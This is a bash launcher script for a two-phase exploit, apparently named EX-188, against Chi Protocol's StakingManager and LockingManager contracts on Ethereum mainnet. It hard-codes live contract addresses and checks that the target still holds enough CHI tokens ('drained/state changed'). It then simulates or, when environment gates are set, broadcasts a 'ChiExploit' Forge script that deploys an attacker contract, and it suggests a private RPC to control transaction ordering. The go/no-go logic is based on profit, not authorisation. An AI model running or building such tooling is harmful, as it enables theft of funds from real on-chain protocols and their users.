#!/usr/bin/env bash
# EX-188 Chi Protocol (Ethereum mainnet, chain id 1) — guarded preflight/dry-run/broadcast.
# Default is simulation (forge script WITHOUT --broadcast). No keys are printed or written.
# EX-188 is NO-GO (max gross $3.61 < $5). Broadcast requires explicit env gate + NO-GO override.
set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
MODE="dryrun"
PHASE="1"
for arg in "$@"; do
  case "$arg" in
    --preflight) MODE="preflight" ;;
    --dry-run|--simulate) MODE="dryrun"; PHASE="1" ;;
    --dry-run-phase1) MODE="dryrun"; PHASE="1" ;;
    --dry-run-phase2) MODE="dryrun"; PHASE="2" ;;
    --broadcast-phase1) MODE="broadcast"; PHASE="1" ;;
    --broadcast-phase2) MODE="broadcast"; PHASE="2" ;;
    -h|--help)
      echo "Usage: RPC_URL=... ./submit.sh [--preflight|--dry-run-phase1|--dry-run-phase2|--broadcast-phase1|--broadcast-phase2]"
      echo "Phase2 must be run only after the LockingManager epoch boundary (see REPORT/README)."
      echo "Broadcast requires: PRIVATE_KEY, CONFIRM_BROADCAST=YES_EX188, CONFIRM_NO_GO_OVERRIDE=YES"
      exit 0 ;;
    *) echo "Unknown argument: $arg" >&2; exit 2 ;;
  esac
done
sanitize() { sed -E 's#https?://[^[:space:]"'"'"']+#<rpc-url>#g'; }

: "${RPC_URL:?set RPC_URL (Ethereum mainnet, chain id 1)}"
SM="0x1402452D1FF1066AcB48Aa2d5E4c0Ca81a8a6B16"
LM_USC="0x06Ad9F7DCF8DB10B1a39168e32ace2425a1F88aE"
LP_USC="0x88d1fFB9F94Fc881ea0D83Dddcdb196EE9DA8739"
CHI="0x3b21418081528845a6DF4e970bD2185545b712ba"
STLP_USC="0x044bCdf7deA1a825B7be24573b738462a4FE9D3f"
IMPL_SM="0x3881d1aAfbc7C519aE7D65177365db9bc283b75D"
IMPL_LM="0xb8aff422aE47A9074271cfc14689EFfF2d4Ac10c"
SLOT_IMPL="0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[ "$CHAIN_ID" = "1" ] || { echo "ABORT: chain id $CHAIN_ID != 1" >&2; exit 1; }
BLOCK="$(cast block-number --rpc-url "$RPC_URL")"
CODE_SM="$(cast code "$SM" --rpc-url "$RPC_URL")"
[ "${#CODE_SM}" -gt 2 ] || { echo "ABORT: no code at StakingManager" >&2; exit 1; }
IMPL_ACT="0x$(cast storage "$SM" "$SLOT_IMPL" --rpc-url "$RPC_URL" | tail -c 41)"
IMPL_ACT_LM="0x$(cast storage "$LM_USC" "$SLOT_IMPL" --rpc-url "$RPC_URL" | tail -c 41)"
[ "$(echo "$IMPL_ACT" | tr 'A-F' 'a-f')" = "$(echo "$IMPL_SM" | tr 'A-F' 'a-f')" ] || { echo "ABORT: StakingManager impl is $IMPL_ACT expected $IMPL_SM" >&2; exit 1; }
[ "$(echo "$IMPL_ACT_LM" | tr 'A-F' 'a-f')" = "$(echo "$IMPL_LM" | tr 'A-F' 'a-f')" ] || { echo "ABORT: LockingManager impl is $IMPL_ACT_LM expected $IMPL_LM" >&2; exit 1; }
PAUSED="$(cast call "$SM" "getIsPaused()(bool)" --rpc-url "$RPC_URL")"
[ "$PAUSED" = "false" ] || { echo "ABORT: StakingManager paused=$PAUSED" >&2; exit 1; }
STAKED="$(cast call "$SM" "getStakedToken(address)(address)" "$LP_USC" --rpc-url "$RPC_URL" | tr 'A-F' 'a-f')"
[ "$STAKED" = "$(echo "$STLP_USC" | tr 'A-F' 'a-f')" ] || { echo "ABORT: stakedToken mismatch $STAKED" >&2; exit 1; }
R_RAW="$(cast call "$SM" "getRewardTokenData(address,address)((uint256,uint256))" "$LP_USC" "$CHI" --rpc-url "$RPC_URL")"
R_VAL="$(echo "$R_RAW" | sed -E 's/ \[[^]]*\]//g; s/[(),]//g' | awk '{print $1}')"
[ "$R_VAL" = "268819476789783162499927" ] || { echo "ABORT: rewardPerStakedToken $R_VAL changed" >&2; exit 1; }
CHI_BAL="$(cast call "$CHI" "balanceOf(address)(uint256)" "$SM" --rpc-url "$RPC_URL" | awk '{print $1}')"
python3 -c 'import sys; sys.exit(0 if int(sys.argv[1]) >= 600000000000000000000000 else 1)' "$CHI_BAL" || { echo "ABORT: SM CHI balance $CHI_BAL < 600,000e18 (drained/state changed)" >&2; exit 1; }
echo "preflight: chain=1 block=$BLOCK SM_impl=$IMPL_ACT LM_impl=$IMPL_ACT_LM paused=false R=$R_VAL SM_CHI=$CHI_BAL"

if [ "$MODE" = "preflight" ]; then
  echo "preflight: OK (read-only). No key used."
  exit 0
fi

if [ "$PHASE" = "2" ]; then
  : "${ATTACKER_CONTRACT:?set ATTACKER_CONTRACT to the ChiAttacker address emitted by phase1}"
  export ATTACKER_CONTRACT
fi
: "${PRIVATE_KEY:?set PRIVATE_KEY env (never printed)}"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
SANITIZED_SENDER="$SENDER"
echo "signer=$SANITIZED_SENDER (key from env; never printed)"

if [ "$MODE" = "broadcast" ]; then
  if [ "${CONFIRM_BROADCAST:-}" != "YES_EX188" ]; then
    echo "ABORT: broadcast requires CONFIRM_BROADCAST=YES_EX188" >&2; exit 1
  fi
  if [ "${CONFIRM_NO_GO_OVERRIDE:-}" != "YES" ]; then
    echo "ABORT: EX-188 is NO-GO (net ~\$2.30 < \$5). Set CONFIRM_NO_GO_OVERRIDE=YES only for audit/diagnostic replay." >&2; exit 1
  fi
fi

export RPC_URL PRIVATE_KEY
cd "$SCRIPT_DIR"
if [ "$PHASE" = "1" ]; then
  SCRIPT="script/ChiExploit.s.sol:Phase1Script"
  BCAST_GATE="YES_EX188"
else
  SCRIPT="script/ChiExploit.s.sol:Phase2Script"
  BCAST_GATE="YES_EX188"
fi

if [ "$MODE" = "broadcast" ]; then
  echo "broadcast: phase $PHASE confirmed; sending via RPC_URL (use private RPC for ordering)"
  forge script "$SCRIPT" --rpc-url "$RPC_URL" --broadcast --slow -vv 2>&1 | sanitize
else
  echo "dry-run: simulating phase $PHASE with forge script WITHOUT --broadcast (nothing is sent)"
  forge script "$SCRIPT" --rpc-url "$RPC_URL" -vv 2>&1 | sanitize
fi
